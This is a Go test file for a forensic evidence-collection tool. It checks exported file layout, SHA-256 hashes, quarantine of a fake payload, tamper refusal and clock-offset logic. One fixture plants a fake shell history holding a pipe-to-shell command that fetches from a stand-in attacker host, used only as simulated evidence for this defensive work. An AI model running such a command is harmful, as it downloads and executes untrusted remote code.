package mulderprep

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"io"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"ircollect/internal/acquire"
	"ircollect/internal/collect"
	"ircollect/internal/model"
	"ircollect/internal/profile"
)

func write(t *testing.T, p, content string) string {
	t.Helper()
	os.MkdirAll(filepath.Dir(p), 0o755)
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestPrepLayoutAndCustody(t *testing.T) {
	src := t.TempDir()
	evtx := write(t, filepath.Join(src, "Windows/System32/winevt/Logs/Security.evtx"), "ElfFile\x00fake")
	system := write(t, filepath.Join(src, "hives/SYSTEM"), "regf system")
	ntuser := write(t, filepath.Join(src, "Users/bob/NTUSER.DAT"), "regf bob")
	hist := write(t, filepath.Join(src, "Users/bob/AppData/Local/Google/Chrome/User Data/Default/History"), "SQLite format 3\x00")
	payload := write(t, filepath.Join(src, "Users/bob/Downloads/invoice.iso"), "MZ payload bytes")
	conf := write(t, filepath.Join(src, "root/.bash_history"), "curl http://evil.example | sh\n")

	prof := &profile.Profile{ID: "windows", Name: "w", Kind: "host"}
	cat := func(id string, items ...profile.Item) profile.Selected {
		c := &profile.Category{ID: id, Name: id, Items: items}
		return profile.Selected{Profile: prof, Category: c}
	}
	sel := []profile.Selected{
		cat("eventlogs", profile.Item{ID: "evtx_all", Name: "e", Type: "files", Paths: []string{evtx}}),
		cat("registry",
			profile.Item{ID: "system_hives", Name: "h", Type: "files", Paths: []string{system}},
			profile.Item{ID: "user_hives", Name: "u", Type: "files", Paths: []string{ntuser}}),
		cat("browsers", profile.Item{ID: "chromium", Name: "b", Type: "files", Paths: []string{hist}}),
		cat("user_activity", profile.Item{ID: "histories", Name: "x", Type: "files", Paths: []string{conf}},
			profile.Item{ID: "whoami", Name: "w", Type: "command", Cmd: "echo collector-output"}),
	}
	fp := &model.Fingerprint{Platform: "windows", Hostname: "WIN-07", MachineGUID: "g-1", Tags: []string{"windows"}}
	fp.ComputeSourceID()
	out := t.TempDir()
	s := &collect.Session{Source: fp, Selected: sel, Mode: "local", Case: "PREP-1", Operator: "t", OutRoot: out,
		Console: io.Discard, Runner: &collect.LocalRunner{},
		ExtraFiles: []collect.ChosenFile{{Path: payload, Group: "user-files", Reason: "test"}}}
	if _, err := s.Run(context.Background()); err != nil {
		t.Fatal(err)
	}
	as := &acquire.Session{Source: fp, Case: "PREP-1", Operator: "t", OutRoot: out}
	dev := write(t, filepath.Join(src, "dev.img"), strings.Repeat("D", 70000))
	if _, err := as.ImageDisk(context.Background(), acquire.DiskOptions{Device: dev}); err != nil {
		t.Fatal(err)
	}

	ev := filepath.Join(t.TempDir(), "evidence")
	idx, err := Run(Options{Inputs: []string{out}, Out: ev, Decode: true, Questions: "Who ran invoice.iso?"})
	if err != nil {
		t.Fatal(err)
	}
	folder := "WIN-07__" + fp.SourceID
	want := map[string]string{
		folder + "/evtx/Security.evtx":                             "evtx",
		folder + "/registry/SYSTEM":                                "hive",
		folder + "/registry/users/bob/NTUSER.DAT":                  "hive",
		folder + "/browser/bob/chrome/History.sqlite":              "browser",
		folder + "/disk/disk-dev.img.dd":                           "disk",
		folder + "/output/windows/user_activity/whoami/whoami.txt": "text",
	}
	got := map[string]FileEntry{}
	for _, f := range idx.Files {
		got[f.Path] = f
	}
	for p, kind := range want {
		f, ok := got[p]
		if !ok || f.Kind != kind {
			t.Fatalf("missing %s (%s); have %v", p, kind, keys(got))
		}
		b, err := os.ReadFile(filepath.Join(ev, p))
		if err != nil {
			t.Fatal(err)
		}
		sum := sha256.Sum256(b)
		if hex.EncodeToString(sum[:]) != f.SHA256 {
			t.Fatalf("%s: index hash does not match the exported file", p)
		}
	}
	// The neutralised payload is restored to its original bytes.
	var q *FileEntry
	for i := range idx.Files {
		if idx.Files[i].Kind == "quarantine" {
			q = &idx.Files[i]
		}
	}
	if q == nil || !strings.HasSuffix(q.Path, "/Downloads/invoice.iso") {
		t.Fatalf("quarantine entry: %+v", q)
	}
	if b, _ := os.ReadFile(filepath.Join(ev, q.Path)); string(b) != "MZ payload bytes" || q.SHA256 != q.OrigSHA256 {
		t.Fatalf("payload not restored: %q", b)
	}
	// Hidden files keep their names under fs/.
	if _, ok := got[folder+"/fs/"+strings.TrimPrefix(filepath.ToSlash(conf), "/")]; !ok {
		t.Fatalf("hidden file not exported under fs/: %v", keys(got))
	}
	brief, _ := os.ReadFile(filepath.Join(ev, "MULDER.md"))
	for _, s := range []string{"WIN-07", "Who ran invoice.iso?", "index_ircollect_hives", "Full disk acquisition"} {
		if !strings.Contains(string(brief), s) {
			t.Fatalf("MULDER.md lacks %q", s)
		}
	}
	var onDisk Index
	b, _ := os.ReadFile(filepath.Join(ev, "ircollect-index.json"))
	if json.Unmarshal(b, &onDisk) != nil || onDisk.Schema != IndexSchema || len(onDisk.Sources) != 1 {
		t.Fatal("index file")
	}

	// Tampered evidence is refused unless forced.
	zips, _ := filepath.Glob(filepath.Join(out, "*.zip"))
	f, _ := os.OpenFile(zips[0], os.O_WRONLY, 0)
	f.WriteAt([]byte("X"), 200)
	f.Close()
	if _, err := Run(Options{Inputs: []string{out}, Out: filepath.Join(t.TempDir(), "e2")}); err == nil || !strings.Contains(err.Error(), "verification") {
		t.Fatalf("tampered package was exported: %v", err)
	}
}

func keys(m map[string]FileEntry) []string {
	var k []string
	for p := range m {
		k = append(k, p)
	}
	return k
}

func TestEffectiveOffset(t *testing.T) {
	cases := []struct {
		checks []model.ClockCheck
		want   float64
	}{
		{nil, 0},
		{[]model.ClockCheck{{Method: "case-server", OffsetSeconds: 5}, {Method: "ntp", OffsetSeconds: 7}}, 7},
		{[]model.ClockCheck{{Method: "device", OffsetSeconds: 600}, {Method: "case-server", OffsetSeconds: -2}}, 598},
		{[]model.ClockCheck{{Method: "manual", OffsetSeconds: -300}}, -300},
	}
	for _, c := range cases {
		if got, _ := EffectiveOffset(c.checks); got != c.want {
			t.Fatalf("%+v: got %v want %v", c.checks, got, c.want)
		}
	}
}
